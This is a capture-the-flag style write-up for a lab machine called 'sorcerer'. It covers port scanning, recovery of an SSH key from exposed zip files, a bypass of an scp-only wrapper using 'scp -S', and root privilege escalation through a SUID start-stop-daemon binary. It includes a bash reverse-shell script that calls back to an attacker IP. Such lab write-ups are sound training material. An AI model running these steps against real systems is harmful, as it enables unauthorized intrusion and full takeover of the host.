## Initial Foothold

Port scan
```
PORT      STATE SERVICE  VERSION
22/tcp    open  ssh      OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey: 
|   2048 81:2a:42:24:b5:90:a1:ce:9b:ac:e7:4e:1d:6d:b4:c6 (RSA)
|   256 d0:73:2a:05:52:7f:89:09:37:76:e3:56:c8:ab:20:99 (ECDSA)
|_  256 3a:2d:de:33:b0:1e:f2:35:0f:8d:c8:d7:8f:f9:e0:0e (ED25519)
80/tcp    open  http     nginx
|_http-title: Site doesn't have a title (text/html).
| http-methods: 
|_  Supported Methods: GET HEAD
111/tcp   open  rpcbind  2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100003  3           2049/udp   nfs
|   100003  3,4         2049/tcp   nfs
|   100005  1,2,3      42329/tcp   mountd
|   100005  1,2,3      59704/udp   mountd
|   100021  1,3,4      33065/tcp   nlockmgr
|   100021  1,3,4      51595/udp   nlockmgr
|   100227  3           2049/tcp   nfs_acl
|_  100227  3           2049/udp   nfs_acl
2049/tcp  open  nfs      3-4 (RPC #100003)
7742/tcp  open  msss?
8080/tcp  open  http     Apache Tomcat 7.0.4
|_http-favicon: Apache Tomcat
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Apache Tomcat/7.0.4
33065/tcp open  nlockmgr 1-4 (RPC #100021)
35835/tcp open  mountd   1-3 (RPC #100005)
42329/tcp open  mountd   1-3 (RPC #100005)
43307/tcp open  mountd   1-3 (RPC #100005)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```
Ports
- 80 (web) - Invalid webpage. Feroxbuster nothing.
- 7742 (web) - Control panel login page. `admin:admin`, `root:root` failed. Feroxbuster to obtain 4 zip files.
```
`┌──(kali㉿kali)-[~/offsec/sorceror]
└─$ feroxbuster -u http://192.168.132.100:7742 -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories.txt -x "txt,html,php,jsp,asp,aspx,zip,odt" -k 
                                                                                                                                                            
 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.13.1
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://192.168.132.100:7742/
 🚩  In-Scope Url          │ 192.168.132.100
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.13.1
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 💲  Extensions            │ [txt, html, php, jsp, asp, aspx, zip, odt]
 🏁  HTTP methods          │ [GET]
 🔓  Insecure              │ true
 🔃  Recursion Depth       │ 4
 🎉  New Version Available │ https://github.com/epi052/feroxbuster/releases/latest
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
404      GET        7l       12w      162c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET       65l      117w     1219c http://192.168.132.100:7742/
200      GET       65l      117w     1219c http://192.168.132.100:7742/index.html
301      GET        7l       12w      178c http://192.168.132.100:7742/default => http://192.168.132.100:7742/default/
200      GET        1l        3w       14c http://192.168.132.100:7742/default/index.html
301      GET        7l       12w      178c http://192.168.132.100:7742/zipfiles => http://192.168.132.100:7742/zipfiles/
200      GET       13l       82w     4741c http://192.168.132.100:7742/zipfiles/miriam.zip
200      GET       13l       82w     4733c http://192.168.132.100:7742/zipfiles/sofia.zip
200      GET       39l      203w    13898c http://192.168.132.100:7742/zipfiles/max.zip
200      GET       13l       81w     4749c http://192.168.132.100:7742/zipfiles/francis.zip
[####################] - 2m    540045/540045  0s      found:9       errors:0      
[####################] - 2m    270000/270000  2728/s  http://192.168.132.100:7742/ 
[####################] - 2m    270000/270000  2717/s  http://192.168.132.100:7742/default/ 
[####################] - 0s    270000/270000  7500000/s http://192.168.132.100:7742/zipfiles/ => Directory listing (add --scan-dir-listings to scan)      
````

Unzip all files and it seems only max has .ssh files. Use his `id_rsa` against everyone to find out that max has a different error message of `ACCESS DENIED`.
```
┌──(kali㉿kali)-[~/…/sorceror/home/max/.ssh]
└─$ ssh -i id_rsa max@sorcerer           
The authenticity of host 'sorcerer (192.168.132.100)' can't be established.
ED25519 key fingerprint is: SHA256:VS30806A83YR6y/jbQ1fv89VM1FjmXYbb9zmKkJ5N+4
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:72: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added 'sorcerer' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
PTY allocation request failed on channel 0
ACCESS DENIED.
usage: scp [-346BCpqrv] [-c cipher] [-F ssh_config] [-i identity_file]
           [-l limit] [-o ssh_option] [-P port] [-S program] source ... target
Connection to sorcerer closed.

┌──(kali㉿kali)-[~/…/sorceror/home/max/.ssh]
└─$ ssh -i id_rsa sofia@sorcerer
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
sofia@sorcerer: Permission denied (publickey).

┌──(kali㉿kali)-[~/…/sorceror/home/max/.ssh]
└─$ ssh -i id_rsa francis@sorcerer
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
francis@sorcerer: Permission denied (publickey).

┌──(kali㉿kali)-[~/…/sorceror/home/max/.ssh]
└─$ ssh -i id_rsa miriam@sorcerer
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
miriam@sorcerer: Permission denied (publickey).
```

From the scp_wrapper, we find out that when you run a plain `ssh -i id_rsa max@target`, `$SSH_ORIGINAL_COMMAND` is **empty**, so it falls through to the `*)` branch and prints the denial. It only runs your command if the string starts with `scp`.
```
┌──(kali㉿kali)-[~/offsec/sorceror/home/max]
└─$ cat scp_wrapper.sh      
#!/bin/bash
case $SSH_ORIGINAL_COMMAND in
 'scp'*)
    $SSH_ORIGINAL_COMMAND
    ;;
 *)
    echo "ACCESS DENIED."
    scp
    ;;
esac                                                                                                                                                          
```

Create a reverse shell to scp in.
```
┌──(kali㉿kali)-[~/…/sorceror/home/max/.ssh]
└─$ nano shell.sh 

#!/bin/bash
bash -i >& /dev/tcp/192.168.45.203/8080 0>&1  

┌──(kali㉿kali)-[~/…/sorceror/home/max/.ssh]
└─$ chmod +x shell.sh                                          

┌──(kali㉿kali)-[~/…/sorceror/home/max/.ssh]
└─$ scp -i id_rsa -p shell.sh max@192.168.132.100:/tmp/shell.sh
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
scp: Received message too long 1094927173
scp: Ensure the remote shell produces no output for non-interactive sessions.
```

Apparently the message is too long. Looks like with need the -O flag. We then call our shell.
```
┌──(kali㉿kali)-[~/…/sorceror/home/max/.ssh]
└─$ scp -O -i id_rsa -p shell.sh max@192.168.132.100:/tmp/shell.sh
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
shell.sh                                  

──(kali㉿kali)-[~/…/sorceror/home/max/.ssh]
└─$ ssh -i id_rsa max@192.168.132.100 "scp -S /tmp/shell.sh x y:"
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
```

Gain access to max.
### Explanation for command
Your `SSH_ORIGINAL_COMMAND` is `scp -S /tmp/shell.sh x y:`. It starts with `scp`, so the glob `'scp'*` matches, and the script runs the string verbatim. The wrapper never looks at the flags — it assumes "starts with scp" means "a harmless file copy." That assumption is the whole vulnerability. It's a blocklist-by-prefix, and `scp` has options that do far more than copy files.

**What `-S` actually does**

`scp` doesn't talk to the remote host itself — it shells out to a transport program (normally `ssh`) and runs the remote `scp` over that pipe. The `-S` flag overrides which program it calls:

> `-S program` — Name of the program to use for the encrypted connection.

So when scp parses `scp -S /tmp/shell.sh x y:`, it tries to establish the connection to host `y` by executing `/tmp/shell.sh` instead of `/usr/bin/ssh`, passing it ssh-style arguments. scp has no idea `/tmp/shell.sh` isn't really ssh — it just `exec`s it. Your script ignores whatever arguments it's handed and fires the reverse shell. scp itself then errors out or hangs, but by then your payload has already run.

### Alternative

Remove the restrictive preamble of the authorized_keys file and try to overwrite the original.
```
scp -O -i id_rsa authorized_keys max@$IP:/home/max/.ssh/authorized_keys
```


## Privesc
- `sudo -l` - cant 
- Check SUID - yes, `start-stop-daemon`
- Check capabilities - nothing

Run GTFObins command. Obtain root
```
start-stop-daemon -S -x /bin/sh -- -p
```

```
max@sorcerer:/tmp$ /usr/sbin/start-stop-daemon -S -x /bin/sh -- -p
# whoami
root
```